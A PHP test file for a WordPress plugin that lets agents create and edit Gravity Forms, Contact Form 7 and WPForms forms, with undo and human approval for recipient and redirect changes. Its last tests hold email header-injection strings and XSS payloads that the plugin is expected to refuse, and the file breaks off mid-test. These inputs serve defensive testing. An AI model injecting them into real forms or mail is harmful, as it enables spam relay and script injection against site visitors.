<?php

namespace RebelCode\SiteSwitchboard\Tests;

use RebelCode\SiteSwitchboard\Abilities\RawSave;
use RebelCode\SiteSwitchboard\Admin\Screens\ActivityScreen;
use RebelCode\SiteSwitchboard\Admin\Screens\Diff;
use RebelCode\SiteSwitchboard\Packs\Bundled\FormsText;
use RebelCode\SiteSwitchboard\Packs\Packs;
use RebelCode\SiteSwitchboard\Safety\Guard;
use RebelCode\SiteSwitchboard\Safety\Journal;
use RebelCode\SiteSwitchboard\Schema;

class Test_Packs_Forms_Write extends AbilitiesTestCase {

	private const TRICKY = 'Size C:\\new "big" \'x\' 🎈';

	private const TYPES = array(
		'gravity-forms'  => 'gravity_form',
		'contact-form-7' => 'cf7_form',
		'wpforms'        => 'wpforms_form',
	);

	public function set_up(): void {
		parent::set_up();
		update_option( 'admin_email', 'admin@example.com' );
		if ( null === Packs::get( 'forms' ) || ! wp_get_ability( 'site-switchboard/update-form' ) ) {
			$this->markTestSkipped( 'No form plugin is installed in this test site.' );
		}
	}

	public function plugins(): array {
		return array(
			'Gravity Forms'  => array( 'gravity-forms' ),
			'Contact Form 7' => array( 'contact-form-7' ),
			'WPForms'        => array( 'wpforms' ),
		);
	}

	private function need( string $plugin ): void {
		$there = array(
			'gravity-forms'  => class_exists( 'GFAPI' ),
			'contact-form-7' => class_exists( 'WPCF7_ContactForm' ),
			'wpforms'        => function_exists( 'wpforms' ),
		);
		if ( ! $there[ $plugin ] ) {
			$this->markTestSkipped( $plugin . ' is not installed in this test site.' );
		}
	}

	/**
	 * A form with a name, an email, a dropdown and a message, and settings of
	 * add-ons the tools know nothing about.
	 */
	private function form( string $plugin, array $over = array() ): int {
		$this->need( $plugin );
		if ( 'gravity-forms' === $plugin ) {
			$id = \GFAPI::add_form( $over + $this->gravity() );
			$this->assertNotWPError( $id );
			return (int) $id;
		}
		if ( 'wpforms' === $plugin ) {
			$form = array(
				'post_type'    => 'wpforms',
				'post_status'  => 'publish',
				'post_title'   => 'Quote',
				'post_excerpt' => $over['about'] ?? 'About',
				'post_content' => wp_slash( wp_json_encode( array_replace_recursive( $this->wpforms_data(), $over ) ) ),
			);
			return (int) RawSave::run(
				static function () use ( $form ) {
					return wp_insert_post( $form );
				}
			);
		}
		$form = \WPCF7_ContactForm::get_template( array( 'title' => 'Quote' ) );
		$form->set_properties( $over + $this->cf7() );
		return (int) $form->save();
	}

	private function gravity(): array {
		return array(
			'title'              => 'Quote',
			'description'        => 'About',
			'button'             => array(
				'type'  => 'text',
				'text'  => 'Send',
				'addon' => 'kept',
			),
			'fields'             => array(
				array(
					'id'    => 1,
					'type'  => 'text',
					'label' => 'Your name',
					'addon' => array( 'deep' => array( 'C:\\dir', 'é "x"' ) ),
				),
				array(
					'id'         => 2,
					'type'       => 'email',
					'label'      => 'Email',
					'isRequired' => true,
				),
				array(
					'id'      => 3,
					'type'    => 'select',
					'label'   => 'Team',
					'choices' => array(
						array(
							'text'  => 'Sales',
							'value' => 's1',
							'price' => '9',
							'addon' => 'kept',
						),
						array(
							'text'  => 'Help',
							'value' => 'h1',
						),
					),
				),
				array(
					'id'    => 4,
					'type'  => 'textarea',
					'label' => 'Message',
				),
			),
			'notifications'      => array(
				'n1' => array(
					'id'               => 'n1',
					'name'             => 'Admin',
					'to'               => 'owner@example.com',
					'toType'           => 'email',
					'bcc'              => 'books@example.com',
					'subject'          => 'New quote',
					'message'          => 'From {Your name:1}',
					'isActive'         => true,
					'from'             => 'site@example.com',
					'addon'            => array( 'x' => 1 ),
					'conditionalLogic' => null,
				),
			),
			'confirmations'      => array(
				'c1' => array(
					'id'          => 'c1',
					'name'        => 'Thanks',
					'isDefault'   => true,
					'type'        => 'message',
					'message'     => 'Thank you',
					'queryString' => 'mail={Email:2}',
				),
			),
			'gravityformsstripe' => array( 'secret_key' => 'addon-setting-value' ),
		);
	}

	private function cf7(): array {
		return array(
			'form'                => "<div class=\"row\"  data-x='1'>\n<label> Your name\n    [text* your-name autocomplete:name]</label>\n</div>\n\n<label> Email\n    [email* your-email]</label>\n\n<label>Team [select team \"Sales|sales@example.com\" \"Help|help@example.com\"]</label>\n\n<label> Message\n    [textarea your-message 40x5]</label>\n\n<!-- the owner's own -->\n[submit id:go \"Send\"]\n",
			'mail'                => array(
				'active'             => true,
				'subject'            => 'New quote',
				'sender'             => 'Site <site@example.com>',
				'recipient'          => 'owner@example.com',
				'body'               => 'From [your-name]',
				'additional_headers' => "X-Own: yes\nReply-To: [your-email]\nBcc: books@example.com",
				'attachments'        => 'uploads/terms.pdf',
				'use_html'           => false,
				'exclude_blank'      => false,
			),
			'messages'            => array(
				'mail_sent_ok' => 'Thank you',
				'mail_sent_ng' => 'Oh "no" \\ é',
			),
			'additional_settings' => 'addon_token: addon-setting-value',
		);
	}

	private function wpforms_data(): array {
		return array(
			'fields'    => array(
				'1' => array(
					'id'    => '1',
					'type'  => 'text',
					'label' => 'Your name',
					'addon' => array( 'deep' => 'C:\\\\dir é "x"' ),
				),
				'2' => array(
					'id'       => '2',
					'type'     => 'email',
					'label'    => 'Email',
					'required' => '1',
				),
				'3' => array(
					'id'      => '3',
					'type'    => 'select',
					'label'   => 'Team',
					'choices' => array(
						'1' => array(
							'label' => 'Sales',
							'value' => 's1',
							'addon' => 'kept',
						),
						'4' => array(
							'label' => 'Help',
							'value' => 'h1',
						),
					),
				),
				'4' => array(
					'id'    => '4',
					'type'  => 'textarea',
					'label' => 'Message',
				),
			),
			'field_id'  => 5,
			'settings'  => array(
				'form_title'          => 'Quote',
				'form_desc'           => 'About',
				'submit_text'         => 'Send',
				'notification_enable' => '1',
				'antispam_secret'     => 'addon-setting-value',
				'notifications'       => array(
					'1' => array(
						'notification_name' => 'Admin',
						'email'             => 'owner@example.com',
						'carboncopy'        => 'books@example.com',
						'sender_address'    => 'site@example.com',
						'subject'           => 'New quote',
						'message'           => 'From {field_id="1"}',
						'addon'             => 'kept',
					),
				),
				'confirmations'       => array(
					'1' => array(
						'name'                => 'Thanks',
						'type'                => 'message',
						'message'             => 'Thank you',
						'page_url_parameters' => 'a={field_id="2"}',
					),
				),
			),
			'providers' => array( 'x' => array( 'api' => 'addon-setting-value' ) ),
			'odd'       => array( 'slash/é' => null ),
		);
	}

	/**
	 * All the plugin has stored of a form, read past its own functions.
	 */
	private function whole( string $plugin, int $id ): array {
		global $wpdb;
		if ( 'gravity-forms' === $plugin ) {
			$row  = $wpdb->get_row( $wpdb->prepare( 'SELECT title, is_active, is_trash FROM %i WHERE id = %d', \GFFormsModel::get_form_table_name(), $id ), ARRAY_A );
			$meta = $wpdb->get_row( $wpdb->prepare( 'SELECT display_meta, confirmations, notifications FROM %i WHERE form_id = %d', \GFFormsModel::get_meta_table_name(), $id ), ARRAY_A );
			return $row + array_map(
				static function ( $json ) {
					return json_decode( $json, true );
				},
				$meta
			);
		}
		$post = $wpdb->get_row( $wpdb->prepare( 'SELECT post_title, post_excerpt, post_content, post_status FROM %i WHERE ID = %d', $wpdb->posts, $id ), ARRAY_A );
		if ( 'wpforms' === $plugin ) {
			$post['data'] = json_decode( $post['post_content'], true );
			return $post;
		}
		$rows = $wpdb->get_results( $wpdb->prepare( 'SELECT meta_key, meta_value FROM %i WHERE post_id = %d ORDER BY meta_key', $wpdb->postmeta, $id ), ARRAY_A );
		// A search copy and a hash of the form, both made anew with every save.
		unset( $post['post_content'] );
		return $post + array_diff_key( array_map( 'maybe_unserialize', array_column( $rows, 'meta_value', 'meta_key' ) ), array( '_hash' => 1 ) );
	}

	/** The IDs of the parts in form(). */
	private function id_of( string $plugin, string $part ): string {
		$ids = array(
			'gravity-forms'  => array( 'name' => '1', 'email' => '2', 'team' => '3', 'message' => '4', 'mail' => 'n1', 'end' => 'c1' ),
			'contact-form-7' => array( 'name' => 'your-name', 'email' => 'your-email', 'team' => 'team', 'message' => 'your-message', 'mail' => 'mail', 'end' => 'mail_sent_ok' ),
			'wpforms'        => array( 'name' => '1', 'email' => '2', 'team' => '3', 'message' => '4', 'mail' => '1', 'end' => '1' ),
		);
		return $ids[ $plugin ][ $part ];
	}

	private function read( string $plugin, int $id ): array {
		return $this->assertOk( $this->run_ability( 'get-form', array( 'plugin' => $plugin, 'form_id' => $id ) ) );
	}

	/** @return array<string,mixed>|\WP_Error */
	private function update( string $plugin, int $id, array $changes, string $version = '' ) {
		global $wpdb;
		// The limit of calls per minute has its own tests.
		$wpdb->query( $wpdb->prepare( 'DELETE FROM %i', Schema::table( 'counters' ) ) );
		return $this->run_ability(
			'update-form',
			array(
				'plugin'   => $plugin,
				'form_id'  => $id,
				'expected' => '' === $version ? $this->read( $plugin, $id )['version'] : $version,
				'changes'  => $changes,
			)
		);
	}

	/** @return array<string,mixed>|\WP_Error */
	private function create( string $plugin, array $over = array() ) {
		return $this->run_ability( 'create-form', $over + $this->contact( $plugin ) );
	}

	private function contact( string $plugin ): array {
		return array(
			'plugin' => $plugin,
			'title'  => 'Contact us',
			'fields' => array(
				array( 'type' => 'name', 'label' => 'Name', 'required' => true ),
				array( 'type' => 'email', 'label' => 'Email', 'required' => true ),
				array( 'type' => 'paragraph', 'label' => 'Message' ),
			),
		);
	}

	private function assertRefused( string $code, $result, string $message = '' ): void {
		$this->assertWPError( $result, $message );
		$this->assertSame( 'site_switchboard_' . $code, $result->get_error_code(), $message . ' ' . $result->get_error_message() );
	}

	private function assertAsks( $result, string $message = '' ): void {
		$this->assertRefused( 'approval_required', $result, $message );
	}

	private function approve( \WP_Error $asked ): void {
		Guard::decide( (int) $asked->get_error_data()['approval_id'], 'approved', $this->admin_id );
	}

	/** @return array<string,mixed> */
	private function approved( string $plugin, int $id, array $changes ): array {
		$asked = $this->update( $plugin, $id, $changes );
		$this->assertAsks( $asked );
		$this->approve( $asked );
		return $this->assertOk( $this->update( $plugin, $id, $changes ) );
	}

	/**
	 * What the plugin itself shows a visitor and mails after a submission.
	 *
	 * @param array<string,string> $answers By field ID.
	 * @return array{page:string,mails:array<int,array<string,mixed>>}
	 */
	private function submit( string $plugin, int $id, array $answers ): array {
		$mails = array();
		$catch = static function ( $sent, array $mail ) use ( &$mails ): bool {
			$mails[] = $mail;
			return true;
		};
		add_filter( 'pre_wp_mail', $catch, 10, 2 );
		if ( 'gravity-forms' === $plugin ) {
			\GFAPI::update_form_property( $id, 'is_active', 1 );
			add_filter( 'gform_is_asynchronous_notifications_enabled', '__return_false' );
			$input = array();
			foreach ( $answers as $field => $answer ) {
				$input[ 'input_' . $field ] = $answer;
			}
			$result = \GFAPI::submit_form( $id, $input );
			unset( \GFFormDisplay::$submission[ $id ] );
			$this->assertTrue( $result['is_valid'], wp_json_encode( $result['validation_messages'] ?? '' ) );
			$page = $result['confirmation_message'];
		} elseif ( 'wpforms' === $plugin ) {
			add_filter( 'wpforms_tasks_entry_emails_trigger_send_same_process', '__return_true' );
			add_filter(
				'wpforms_process_before_form_data',
				static function ( array $form ): array {
					unset( $form['settings']['ajax_submit'] );
					return $form;
				}
			);
			// WPForms wants a nonce from anyone who is signed in.
			wp_set_current_user( 0 );
			$_POST['wpforms'] = wp_slash( array( 'id' => $id, 'fields' => $answers ) );
			$process          = wpforms()->obj( 'process' );
			$process->errors  = array();
			$process->process( wp_unslash( $_POST['wpforms'] ) );
			$this->assertSame( array(), $process->errors );
			$page = $process->get_confirmation_message( $process->form_data, $process->fields, 0 );
			wp_set_current_user( $this->admin_id );
		} else {
			$now = new \ReflectionProperty( \WPCF7_Submission::class, 'instance' );
			$now->setAccessible( true );
			$now->setValue( null, null );
			add_filter( 'wpcf7_skip_spam_check', '__return_true' );
			$_POST  = wp_slash( array( '_wpcf7' => $id, '_wpcf7_unit_tag' => 'wpcf7-f' . $id . '-o1' ) + $answers );
			$result = wpcf7_contact_form( $id )->submit();
			$now->setValue( null, null );
			$this->assertSame( 'mail_sent', $result['status'], $result['message'] );
			$page = $result['message'];
		}
		$_POST = array();
		remove_filter( 'pre_wp_mail', $catch );
		return array( 'page' => $page, 'mails' => $mails );
	}

	/**
	 * The page and the mails as a browser reads their codes, and as text without tags.
	 *
	 * @param array{page:string,mails:array<int,array<string,mixed>>} $sent
	 */
	private function as_read( array $sent ): string {
		$out = '';
		foreach ( array_merge( array( $sent['page'] ), array_column( $sent['mails'], 'subject' ), array_column( $sent['mails'], 'message' ) ) as $text ) {
			$text = preg_replace( '/(&#(?:x[0-9a-f]+|\d+)|&(?:lt|gt|quot|amp))(?!;)(?![0-9a-f])/i', '$1;', $text );
			$out .= "\n" . html_entity_decode( $text, ENT_QUOTES | ENT_HTML5, 'UTF-8' ) . "\n" . html_entity_decode( wp_strip_all_tags( $text ), ENT_QUOTES | ENT_HTML5, 'UTF-8' );
		}
		return $out;
	}

	/** @return array<int,string> */
	private function mails( string $plugin, int $id ): string {
		$form = $this->whole( $plugin, $id );
		$at   = array(
			'gravity-forms'  => array( 'notifications', 'n1', 'to' ),
			'contact-form-7' => array( '_mail', 'recipient' ),
			'wpforms'        => array( 'data', 'settings', 'notifications', 1, 'email' ),
		);
		return _wp_array_get( $form, $at[ $plugin ] );
	}

	/** @dataProvider plugins */
	public function test_create_makes_the_form_and_undo_moves_it_to_the_trash( string $plugin ): void {
		$this->need( $plugin );
		$made = $this->assertOk( $this->create( $plugin, array( 'title' => 'Say "hi" \\ 🎈' ) ) );
		$row  = $this->assertJournaled( $made, self::TYPES[ $plugin ], 'create-form' );
		$this->assertSame( (string) $made['form_id'], $row['object_id'] );
		$form = $this->read( $plugin, $made['form_id'] );
		$this->assertSame( $made['version'], $form['version'] );
		$this->assertSame( 'Say "hi" \\ 🎈', html_entity_decode( $form['title'] ) );
		$this->assertSame( array( 'Name', 'Email', 'Message' ), array_column( $form['fields'], 'label' ) );
		$this->assertCount( 3, $made['new_fields'] );
		$this->assertSame( 'gravity-forms' !== $plugin, $made['active'] );
		$this->assertStringContainsString( 'inactive', $made['notes'][0] );
		if ( 'gravity-forms' === $plugin ) {
			$this->assertFalse( $form['active'] );
		}

		$this->assertTrue( Journal::undo_change( $made['change_id'] ) );
		$after = $this->whole( $plugin, $made['form_id'] );
		$this->assertSame( 'gravity-forms' === $plugin ? '1' : 'trash', $after['is_trash'] ?? $after['post_status'], 'still there, in the trash' );
		$this->assertWPError( $this->run_ability( 'get-form', array( 'plugin' => $plugin, 'form_id' => $made['form_id'] ) ) );
	}

	/** @dataProvider plugins */
	public function test_create_sends_to_the_admin_address_and_replies_to_the_visitor( string $plugin ): void {
		$this->need( $plugin );
		$made = $this->assertOk( $this->create( $plugin ) );
		$this->assertSame( 'New submission from Contact us', $this->read( $plugin, $made['form_id'] )['notifications'][0]['subject'] );
		$form = $this->whole( $plugin, $made['form_id'] );
		if ( 'gravity-forms' === $plugin ) {
			$mail = current( $form['notifications'] );
			$this->assertSame( array( '{admin_email}', '{Email:2}', '{all_fields}' ), array( $mail['to'], $mail['replyTo'], $mail['message'] ) );
		} elseif ( 'wpforms' === $plugin ) {
			$mail = $form['data']['settings']['notifications'][1];
			$this->assertSame( array( '{admin_email}', '{field_id="2"}', '{all_fields}' ), array( $mail['email'], $mail['replyto'], $mail['message'] ) );
		} else {
			$mail = $form['_mail'];
			$this->assertSame( array( '[_site_admin_email]', 'Reply-To: [your-email]', "Name: [your-name]\nEmail: [your-email]\nMessage: [your-message]" ), array( $mail['recipient'], $mail['additional_headers'], $mail['body'] ) );
		}
	}

	/** @dataProvider plugins */
	public function test_create_makes_every_field_type_the_plugin_has( string $plugin ): void {
		$this->need( $plugin );
		$types  = array( 'text', 'paragraph', 'email', 'number', 'dropdown', 'radio', 'checkboxes', 'name' );
		$types  = array_merge( $types, 'wpforms' === $plugin ? array() : array( 'phone', 'website', 'date', 'consent' ), 'gravity-forms' === $plugin ? array( 'address' ) : array() );
		$fields = array();
		foreach ( $types as $type ) {
			$fields[] = array( 'type' => $type, 'label' => 'A ' . $type ) + ( in_array( $type, array( 'dropdown', 'radio', 'checkboxes' ), true ) ? array( 'choices' => array( 'One', 'Two' ) ) : array() );
		}
		$made = $this->assertOk( $this->create( $plugin, array( 'fields' => $fields ) ) );
		$this->assertSame( array_column( $fields, 'label' ), array_column( $this->read( $plugin, $made['form_id'] )['fields'], 'label' ) );
		$html = 'gravity-forms' === $plugin ? \GFForms::get_form( $made['form_id'], true, true, true ) : do_shortcode( 'wpforms' === $plugin ? '[wpforms id="' . $made['form_id'] . '"]' : '[contact-form-7 id="' . $made['form_id'] . '"]' );
		foreach ( $types as $type ) {
			$this->assertStringContainsString( 'A ' . $type, $html, 'the plugin shows it' );
		}
	}

	public function test_types_a_plugin_does_not_have_are_refused_by_name(): void {
		$this->need( 'wpforms' );
		foreach ( array( 'phone', 'website', 'date', 'address' ) as $type ) {
			$result = $this->create( 'wpforms', array( 'fields' => array( array( 'type' => $type, 'label' => 'X' ) ) ) );
			$this->assertRefused( 'not_supported', $result );
			$this->assertStringContainsString( 'WPForms Lite', $result->get_error_message() );
		}
		$this->assertRefused( 'not_supported', $this->create( 'wpforms', array( 'fields' => array( array( 'type' => 'consent', 'label' => 'X' ) ) ) ) );
		$this->need( 'contact-form-7' );
		$this->assertRefused( 'not_supported', $this->create( 'contact-form-7', array( 'fields' => array( array( 'type' => 'address', 'label' => 'X' ) ) ) ) );
		$this->assertSame( 0, $this->count_rows( 'changes' ) );
	}

	/** @dataProvider plugins */
	public function test_field_changes_leave_the_rest_of_the_form_as_it_was( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$name   = $this->id_of( $plugin, 'name' );
		$team   = $this->id_of( $plugin, 'team' );
		$result = $this->assertOk(
			$this->update(
				$plugin,
				$id,
				array(
					array( 'action' => 'change-field', 'field' => $name, 'label' => self::TRICKY, 'required' => 'contact-form-7' !== $plugin, 'placeholder' => 'Jane' ),
					array( 'action' => 'change-field', 'field' => $team, 'choices' => array( 'Help', 'Other', 'Sales' ) ),
				)
			)
		);
		$this->assertSame( array(), $result['notes'] );
		$want   = $before;
		if ( 'gravity-forms' === $plugin ) {
			$want['display_meta']['fields'][0]['label']       = self::TRICKY;
			$want['display_meta']['fields'][0]['isRequired']  = true;
			$want['display_meta']['fields'][0]['placeholder'] = 'Jane';
			list( $sales, $help )                             = $before['display_meta']['fields'][2]['choices'];
			$want['display_meta']['fields'][2]['choices']     = array( $help, array( 'text' => 'Other', 'value' => 'Other', 'isSelected' => false, 'price' => '' ), $sales );
		} elseif ( 'wpforms' === $plugin ) {
			$want['data']['fields'][1]['label']       = str_replace( '\\', '\\\\', self::TRICKY );
			$want['data']['fields'][1]['placeholder'] = 'Jane';
			$want['data']['fields'][1]['required']    = '1';
			$choices                                  = $before['data']['fields'][3]['choices'];
			$want['data']['fields'][3]['choices']     = array( 4 => $choices[4], 5 => array( 'label' => 'Other', 'value' => '', 'image' => '' ), 1 => $choices[1] );
			unset( $want['post_content'] );
		} else {
			$want['_form'] = str_replace(
				array( "Your name\n    [text* your-name autocomplete:name]", '"Sales|sales@example.com" "Help|help@example.com"' ),
				array( self::TRICKY . "\n    [text your-name autocomplete:name placeholder \"Jane\"]", '"Help|help@example.com" "Other" "Sales|sales@example.com"' ),
				$before['_form']
			);
		}
		$now = array_intersect_key( $this->whole( $plugin, $id ), $want );
		$this->assertSame( $want, $now );
		$this->assertSame( self::TRICKY, $this->read( $plugin, $id )['fields'][0]['label'] );

		$this->assertTrue( Journal::undo_change( $result['change_id'] ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_fields_are_added_moved_and_removed_and_undo_brings_one_back_with_its_id( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$labels = function () use ( $plugin, $id ): array {
			return array_column( $this->read( $plugin, $id )['fields'], 'label' );
		};
		$added  = $this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'add-field', 'type' => 'text', 'label' => 'Order number', 'after' => $this->id_of( $plugin, 'name' ) ) ) ) );
		$this->assertSame( array( 'Your name', 'Order number', 'Email', 'Team', 'Message' ), $labels() );
		$new = $added['new_fields'][0]['id'];
		$this->assertStringContainsString( '{field:' . $new . '}', implode( ' ', $added['notes'] ), 'the emails do not hold it yet' );
		$moved = $this->approved( $plugin, $id, array( array( 'action' => 'move-field', 'field' => $new, 'after' => $this->id_of( $plugin, 'message' ) ) ) );
		$this->assertSame( array( 'Your name', 'Email', 'Team', 'Message', 'Order number' ), $labels() );

		$full  = $this->whole( $plugin, $id );
		$input = array( array( 'action' => 'remove-field', 'field' => $new ) );
		$asked = $this->update( $plugin, $id, $input );
		$this->assertAsks( $asked, 'removing a field asks a trusted agent too' );
		$this->assertSame( $full, $this->whole( $plugin, $id ) );
		$this->approve( $asked );
		$gone = $this->assertOk( $this->update( $plugin, $id, $input ) );
		$this->assertSame( array( 'Your name', 'Email', 'Team', 'Message' ), $labels() );
		$this->assertTrue( Journal::undo_change( $gone['change_id'] ) );
		$this->assertSame( $full, $this->whole( $plugin, $id ) );
		$this->assertTrue( Journal::undo_change( $moved['change_id'] ) );
		$this->assertTrue( Journal::undo_change( $added['change_id'] ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_texts_of_the_form_its_email_and_its_message_change( string $plugin ): void {
		$id      = $this->form( $plugin );
		$before  = $this->whole( $plugin, $id );
		$form    = array( 'action' => 'form', 'title' => 'New title', 'submit_text' => 'Go' ) + ( 'contact-form-7' === $plugin ? array() : array( 'description' => 'Two <strong>words</strong>' ) );
		$changes = array(
			$form,
			array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'subject' => 'Hi from us', 'message' => 'Of {field:' . $this->id_of( $plugin, 'email' ) . "}\n{all_fields}" ),
			array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ), 'message' => 'Thanks, <em>talk soon</em>' ),
		);
		$result  = $this->assertOk( $this->update( $plugin, $id, $changes ) );
		$now     = $this->read( $plugin, $id );
		$this->assertSame( array( 'New title', 'Go' ), array( $now['title'], $now['submit_text'] ) );
		$tags = array(
			'gravity-forms'  => "Of {Email:2}\n{all_fields}",
			'contact-form-7' => "Of [your-email]\nYour name: [your-name]\nEmail: [your-email]\nTeam: [team]\nMessage: [your-message]",
			'wpforms'        => "Of {field_id=\"2\"}\n{all_fields}",
		);
		$this->assertSame( $tags[ $plugin ], $now['notifications'][0]['message'] );
		$this->assertSame( 'Thanks, <em>talk soon</em>', $now['confirmations'][0]['message'] );
		$this->assertSame( 'owner@example.com', $this->mails( $plugin, $id ) );
		$this->assertTrue( Journal::undo_change( $result['change_id'] ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_a_new_recipient_asks_shows_only_the_owner_and_runs_once_approved( string $plugin ): void {
		$id      = $this->form( $plugin );
		$before  = $this->whole( $plugin, $id );
		$changes = array( array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'add_to' => array( 'sales.team@example.com' ) ) );
		$asked   = $this->update( $plugin, $id, $changes );
		$this->assertAsks( $asked );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
		$this->assertOnlyTheCardShows( array( 'sales.team@example.com', 'owner@example.com' ), $asked );
		$this->approve( $asked );
		$result = $this->assertOk( $this->update( $plugin, $id, $changes ) );
		$this->assertSame( array( 'owner@example.com', 'sales.team@example.com' ), array_map( 'trim', explode( ',', $this->mails( $plugin, $id ) ) ) );
		$this->assertStringNotContainsString( 'sales.team@', wp_json_encode( $result ) );
		$this->assertTrue( Journal::undo_change( $result['change_id'] ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_an_approval_does_not_run_on_a_form_that_changed_since( string $plugin ): void {
		$id      = $this->form( $plugin );
		$version = $this->read( $plugin, $id )['version'];
		$changes = array( array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'to' => array( 'sales@example.com' ) ) );
		$asked   = $this->update( $plugin, $id, $changes );
		$this->assertAsks( $asked );
		$this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'Other' ) ) ) );
		$this->approve( $asked );
		$this->assertRefused( 'conflict', $this->update( $plugin, $id, $changes, $version ) );
		$this->assertAsks( $this->update( $plugin, $id, $changes ), 'with the new version it is a new request' );
		$this->assertSame( 'owner@example.com', $this->mails( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_everything_that_moves_mail_or_visitors_asks( string $plugin ): void {
		$id    = $this->form( $plugin );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$page  = self::factory()->post->create( array( 'post_type' => 'page' ) );
		$cases = array(
			'to'       => $mail + array( 'to' => array( 'sales@example.com' ) ),
			'admin'    => $mail + array( 'to' => array( '{admin_email}' ) ),
			'field'    => $mail + array( 'to' => array( '{field:' . $this->id_of( $plugin, 'email' ) . '}' ) ),
			'reply_to' => $mail + array( 'reply_to' => 'sales@example.com' ),
		);
		if ( 'contact-form-7' === $plugin ) {
			$cases['on'] = array( 'action' => 'notification', 'notification' => 'mail_2', 'active' => true );
			$this->assertRefused( 'not_supported', $this->update( $plugin, $id, array( $end + array( 'url' => 'https://example.com/thanks' ) ) ) );
			$this->assertRefused( 'not_supported', $this->update( $plugin, $id, array( $mail + array( 'active' => false ) ) ) );
		} else {
			$cases += array(
				'off'  => $mail + array( 'active' => false ),
				'url'  => $end + array( 'url' => 'https://example.com/thanks?a=1' ),
				'page' => $end + array( 'page_id' => $page ),
			);
		}
		$before = $this->whole( $plugin, $id );
		foreach ( $cases as $name => $change ) {
			$this->assertAsks( $this->update( $plugin, $id, array( $change ) ), $name );
		}
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
		foreach ( $cases as $name => $change ) {
			$asked = $this->update( $plugin, $id, array( $change ) );
			$this->approve( $asked );
			$done = $this->assertOk( $this->update( $plugin, $id, array( $change ) ) );
			$this->assertNotSame( $before, $this->whole( $plugin, $id ), $name );
			$this->assertTrue( Journal::undo_change( $done['change_id'] ), $name );
			$this->assertSame( $before, $this->whole( $plugin, $id ), $name );
		}
	}

	/** @dataProvider plugins */
	public function test_creating_with_another_recipient_or_a_redirect_asks( string $plugin ): void {
		$this->need( $plugin );
		$this->assertAsks( $this->create( $plugin, array( 'notification' => array( 'to' => array( 'sales@example.com' ) ) ) ) );
		$this->assertAsks( $this->create( $plugin, array( 'notification' => array( 'reply_to' => 'sales@example.com' ) ) ) );
		$this->assertAsks( $this->create( $plugin, array( 'notification' => array( 'to' => array( '{field:2}' ) ) ) ) );
		if ( 'contact-form-7' !== $plugin ) {
			$asked = $this->create( $plugin, array( 'confirmation' => array( 'url' => 'https://example.com/thanks' ) ) );
			$this->assertAsks( $asked );
			$this->approve( $asked );
			$made = $this->assertOk( $this->create( $plugin, array( 'confirmation' => array( 'url' => 'https://example.com/thanks' ) ) ) );
			$this->assertStringContainsString( 'example.com', wp_json_encode( $this->read( $plugin, $made['form_id'] )['confirmations'] ) );
			$this->assertSame( 1, $this->count_rows( 'changes' ) );
			return;
		}
		$this->assertSame( 0, $this->count_rows( 'changes' ) );
	}

	/** @dataProvider plugins */
	public function test_addresses_and_subjects_can_not_smuggle_in_a_recipient( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$mail   = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$bad    = array(
			"a@example.com\nBcc: b@example.com",
			"a@example.com\r\nBcc: b@example.com",
			'a@example.com, b@example.com',
			'a@example.com;b@example.com',
			'Sales <a@example.com>',
			'"b@example.com" <a@example.com>',
			"a@example.com\n",
			'a@example.com%0ABcc:b@example.com',
			'{user:user_email}',
			'[_post_author_email]',
			'{field:' . $this->id_of( $plugin, 'name' ) . '}',
			'{field:99}',
			'',
		);
		foreach ( $bad as $address ) {
			foreach ( array( 'to', 'add_to' ) as $key ) {
				$this->assertWPError( $this->update( $plugin, $id, array( $mail + array( $key => array( $address ) ) ) ), $address );
			}
			if ( '' !== $address ) {
				$result = $this->update( $plugin, $id, array( $mail + array( 'reply_to' => $address ) ) );
				$this->assertWPError( $result, $address );
				$this->assertNotSame( 'site_switchboard_approval_required', $result->get_error_code(), $address );
			}
		}
		$this->assertRefused( 'bad_text', $this->update( $plugin, $id, array( $mail + array( 'subject' => "Hi\nBcc: b@example.com" ) ) ) );
		$this->assertRefused( 'bad_text', $this->update( $plugin, $id, array( $mail + array( 'subject' => "Hi\rBcc: b@example.com" ) ) ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
		$this->assertSame( 0, $this->count_rows( 'approvals' ) );
	}

	/** @dataProvider plugins */
	public function test_scripts_handlers_and_tags_with_user_data_are_refused( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$field  = array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ) );
		$mail   = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end    = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		foreach ( array( '<script>alert(1)</script>', '<a href="#" onclick="x()">a</a>', '<img src=x onerror=x()>', '<a href="javascript:x()">a</a>', '&lt;script&gt;x&lt;/script&gt;', '<iframe src="https://example.com"></iframe>', '<input name="x">' ) as $text ) {
			$this->assertRefused( 'unsafe_html', $this->update( $plugin, $id, array( $field + array( 'label' => $text ) ) ), $text );
			$this->assertRefused( 'unsafe_html', $this->update( $plugin, $id, array( $mail + array( 'message' => $text ) ) ), $text );
